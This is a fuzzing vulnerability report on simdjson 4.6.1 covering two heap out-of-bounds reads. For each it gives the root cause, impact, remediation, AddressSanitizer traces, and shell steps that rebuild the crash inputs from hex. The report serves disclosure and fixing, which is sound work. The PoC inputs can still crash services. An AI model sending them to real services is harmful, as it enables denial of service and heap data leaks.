# simdjson

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-125
**Upstream report**: [#2815](https://github.com/simdjson/simdjson/issues/2815)
**Evidence type**: ASAN

---


## Finding 1: 1-byte heap-buffer-overflow in parse_unpadded/parse_into_document_unpadded on truncated nested JSON

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `src/generic/stage2/json_iterator.h:181 (object_continue) and :222 (array_continue) switch(*advance())`

**Root cause.** simdjson 4.6.1's parse_unpadded / parse_into_document_unpadded parse truncated nested JSON (e.g. '[[', '[[[', '{"k":{"k":4}') in UNPADDED mode. During stage2, the walk_document state machine executes switch(*advance()) at object_continue/array_continue. advance() returns &buf[*(next_structural++)], and stage1 writes a sentinel index equal to len after the last real structural character, so the code reads buf[len] - one byte past the end of the input buffer - causing a 1-byte heap-buffer-overflow. This is simdjson issue #2815, fixed upstream in commit 20b2871 by having the UNPADDED-specialized json_iterator::peek()/advance() return a static sentinel byte when the index is out of range. This workspace checkout (HEAD=b3072d2) predates the fix, so the bug reproduces reliably.

**Impact.** Any service that feeds untrusted JSON to parse_unpadded or parse_into_document_unpadded (HTTP APIs, config/log parsers, multi-tenant JSON gateways, etc.) can be crashed by a tiny 4-13 byte malformed input. Under AddressSanitizer the process aborts with SIGABRT(134) -> remote DoS; in a non-instrumented build the 1-byte out-of-bounds read fetches one heap byte past the input allocation, enabling a 1-byte information leak of adjacent heap data (or heap metadata) and heap-layout probing. Because it is a 1-byte read only, direct RCE is not realistic; the practical impact is reliable DoS plus heap-byte disclosure in a widely deployed parsing library.

**Remediation.** Upgrade to a simdjson version containing fix commit 20b2871 (it makes the UNPADDED-specialized json_iterator::peek()/advance() return a static unpadded_eof_sentinel byte for out-of-range indices, preventing reads of buf[len]). If upgrading is not possible, call parse_unpadded only with a buffer that has len+SIMDJSON_PADDING padding bytes (i.e. use the padded parse() API), or add a length pre-check for truncated-container inputs. Add truncated-nested-JSON inputs to regression tests (upstream tests/dom/unpadded_tests.cpp already has an 'at_end' family).

**Reproduction.**

- PoC file: `afl_crash_000000_array_trunc.bin`
- Exit code: `134`

```
=================================================================
==1350161==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x602000000016 at pc 0x000000559685 bp 0x7ffcb9c60530 sp 0x7ffcb9c60528
READ of size 1 at 0x602000000016 thread T0
    #0 0x559684 in simdjson::error_code simdjson::haswell::(anonymous namespace)::stage2::json_iterator::walk_document<false, simdjson::haswell::(anonymous namespace)::stage2::tape_builder_impl<true> >(simdjson::haswell::(anonymous namespace)::stage2::tape_builder_impl<true>&) /work:222:11
    #1 0x559684 in simdjson::error_code simdjson::haswell::(anonymous namespace)::stage2::tape_builder::parse_document<false>(simdjson::haswell::dom_parser_implementation&, simdjson::dom::document&) /work:116:19
    #2 0x559684 in simdjson::haswell::dom_parser_implementation::stage2(simdjson::dom::document&) /work:143:10
    #3 0x5981a0 in simdjson::haswell::dom_parser_implementation::parse(unsigned char const*, unsigned long, simdjson::dom::document&) /work:162:10
    #4 0x504a06 in simdjson::dom::parser::parse_into_document_unpadded(simdjson::dom::document&, unsigned char const*, unsigned long) & /work:159:28
    #5 0x504582 in simdjson::dom::parser::parse_unpadded(unsigned char const*, unsigned long) & /work:196:10
    #6 0x4d750d in (anonymous namespace)::fuzz_parse_unpadded(unsigned char const*, unsigned long) /work:35:41
    #7 0x4d7274 in LLVMFuzzerTestOneInput /work
    #8 0x50fda8 in main /work:44:3
    #9 0x7f441050cd8f  (/lib/x86_64-linux-gnu/libc.so.6+0x2
```

**Reproducer command.**

```bash
# ===== standalone reproduction steps (any machine, no need for this server) =====
# 1) rebuild the POC file from the embedded hex (VUL-01 main PoC: truncated array '[['):
echo '005b5b5d090d' | xxd -r -p > vuln1_poc.bin
# 2) prepare the simdjson source (4.6.1, only versions before fix commit 20b2871 can reproduce):
#    git clone --branch v4.6.1 https://github.com/simdjson/simdjson.git   (or use the version under test)
# 3) save harness.cpp (the comprehensive harness from this report context) and afl_simple_driver.cpp (AFL++ non-persistent driver,
#    an exact malloc + redzone placed at the end of the input block is a necessary condition for catching the 1-byte buf[len] out-of-bounds):
#    compile (afl-clang-fast or any compiler supporting ASAN):
#    AFL_USE_ASAN=1 afl-clang-fast++ -std=c++17 -O1 -g -fsanitize=undefined -fno-sanitize-recover=all \
#      -I<simdjson>/include -I<simdjson>/src harness.cpp afl_simple_driver.cpp <simdjson>/src/simdjson.cpp \
#      -pthread -ldl -o simdjson_parse_unpadded_afl_file
#    or plain clang++: clang++ -std=c++17 -O1 -g -fsanitize=address -fno-sanitize-recover=all -I<simdjson>/include \
#      -I<simdjson>/src harness.cpp afl_simple_driver.cpp <simdjson>/src/simdjson.cpp -pthread -ldl -o repro
# 4) reproduce (expected exit=134 + AddressSanitizer heap-buffer-overflow @ json_iterator.h:222):
ASAN_OPTIONS=detect_leaks=0:abort_on_error=1 ./simdjson_parse_unpadded_afl_file vuln1_poc.bin
#    another VUL-01 PoC (rank2 truncated object): echo '017b226b223a7b226b223a347d' | xxd -r -p > v1b.bin && ./simdjson_parse_unpadded_afl_file v1b.bin
#    note: an exact-size malloc driver (this driver) must be used; libFuzzer's mmap input layout cannot detect this 1-byte out-of-bounds.
```

---

## Finding 2: 32-byte SIMD out-of-bounds read in parse_many(stream_format::json_sequence) lazy parsing of truncated documents

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `include/simdjson/haswell/simd.h:83 (base8_numeric<unsigned char>::load -> _mm256_loadu_si256), via src/generic/stage2/stringparsing.h:155 (parse_string -> backslash_and_quote::copy_and_find)`

**Root cause.** In the parse_many stream_format::json_sequence path, lazy parsing (document_stream iterator, one document per stage2_next) of inputs containing truncated strings/documents (e.g. RS 0x1e separator followed by an incomplete object and a trailing quote cluster) produces src pointers that pass the end of the padded buffer. stringparsing::parse_string calls backslash_and_quote::copy_and_find without a remaining-length check; that helper performs a 32-byte AVX2 wide load (_mm256_loadu_si256) on src, reading 0-28 bytes past the start of the end of the padded_string buffer (len+SIMDJSON_PADDING=len+64) and up to ~60 bytes beyond, causing a heap-buffer-overflow. The padded_string allocation is correct (len+64) and the harness usage fully complies with the API contract (same as the official fuzz_ndjson), so this is a genuine library-internal defect independent of #2815.

**Impact.** Any service using parse_many(..., stream_format::json_sequence) to process multi-document JSON streams (NDJSON/log pipelines, message-queue consumers, streaming APIs) can be hit by a 32-byte SIMD wide read past the buffer on a truncated json_sequence input; under ASAN this reliably aborts with SIGABRT(134) -> remote DoS. In a non-instrumented build the over-read extends up to ~60 bytes past the padded buffer, disclosing adjacent heap contents and aiding heap-layout probing. Because the access is read-only, direct RCE is not realistic. Unlike VUL-01, this defect is also caught by ASAN under libFuzzer's mmap input layout (cross-check rc=134), so it is reachable across multiple build/invocation styles.

**Remediation.** Add a remaining-length bounds check before the SIMD wide read in stringparsing::parse_string (e.g. fall back to byte-wise/bounded copy when fewer than SIMDJSON_PADDING bytes remain before the end of the padded buffer), and/or clamp out-of-range src pointers when document_stream/stage2_next computes document-boundary indices. Add regression tests for parse_many json_sequence lazy parsing (RS separator combined with truncated strings/documents). Report this finding upstream (simdjson 4.6.1 is still affected).

**Reproduction.**

- PoC file: `afl_crash_r6_000002_parse_many_jsonseq.bin`
- Exit code: `134`

```
=================================================================
==1350224==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x60700000016a at pc 0x00000058e880 bp 0x7ffd203280b0 sp 0x7ffd203280a8
READ of size 32 at 0x60700000016a thread T0
    #0 0x58e87f in simdjson::haswell::(anonymous namespace)::simd::base8_numeric<unsigned char>::load(unsigned char const*) /work:83:14
    #1 0x58e87f in simdjson::haswell::(anonymous namespace)::simd::simd8<unsigned char>::simd8(unsigned char const*) /work:236:61
    #2 0x58e87f in simdjson::haswell::(anonymous namespace)::backslash_and_quote::copy_and_find(unsigned char const*, unsigned char*) /work:35:18
    #3 0x58e87f in simdjson::haswell::(anonymous namespace)::stringparsing::parse_string(unsigned char const*, unsigned char*, bool) /work:155:23
    #4 0x58e87f in simdjson::haswell::(anonymous namespace)::stage2::tape_builder_impl<false>::visit_string(simdjson::haswell::(anonymous namespace)::stage2::json_iterator&, unsigned char const*, bool) /work:197:11
    #5 0x58e87f in simdjson::error_code simdjson::haswell::(anonymous namespace)::stage2::json_iterator::visit_primitive<simdjson::haswell::(anonymous namespace)::stage2::tape_builder_impl<false> >(simdjson::haswell::(anonymous namespace)::stage2::tape_builder_impl<false>&, unsigned char const*) /work:321:20
    #6 0x58e87f in simdjson::haswell::(anonymous namespace)::stage2::tape_builder_impl<false>::visit_primitive(simdjson::haswell::(anonymous namespace)::stage2::json_iterator&, unsigned char const*) /work:130:15
    #7 0x58e87f in simdjson::error_code simdjson::haswell::(anonymous name
```

**Reproducer command.**

```bash
# ===== standalone reproduction steps (any machine) =====
# 1) rebuild the POC file (VUL-02 main PoC: json_sequence truncated stream):
echo '0201f8001e7b226b223a1e0a0a0a223a6b7f' | xxd -r -p > vuln2_poc.bin
# 2) prepare the simdjson 4.6.1 source and compile (same as VUL-01, needs harness.cpp + afl_simple_driver.cpp):
#    AFL_USE_ASAN=1 afl-clang-fast++ -std=c++17 -O1 -g -fsanitize=undefined -fno-sanitize-recover=all \
#      -I<simdjson>/include -I<simdjson>/src harness.cpp afl_simple_driver.cpp <simdjson>/src/simdjson.cpp \
#      -pthread -ldl -o simdjson_parse_unpadded_afl_file
# 3) reproduce (expected exit=134 + AddressSanitizer heap-buffer-overflow READ of size 32 @ simd.h:83):
ASAN_OPTIONS=detect_leaks=0:abort_on_error=1 ./simdjson_parse_unpadded_afl_file vuln2_poc.bin
#    this defect can also be detected by the libFuzzer binary: ./simdjson_parse_unpadded_fuzzer -runs=0 vuln2_poc.bin  (rc=134)
#    for another VUL-02 PoC see the hex embedded in trigger_paths (56B large batch=1815 variant).
```

---
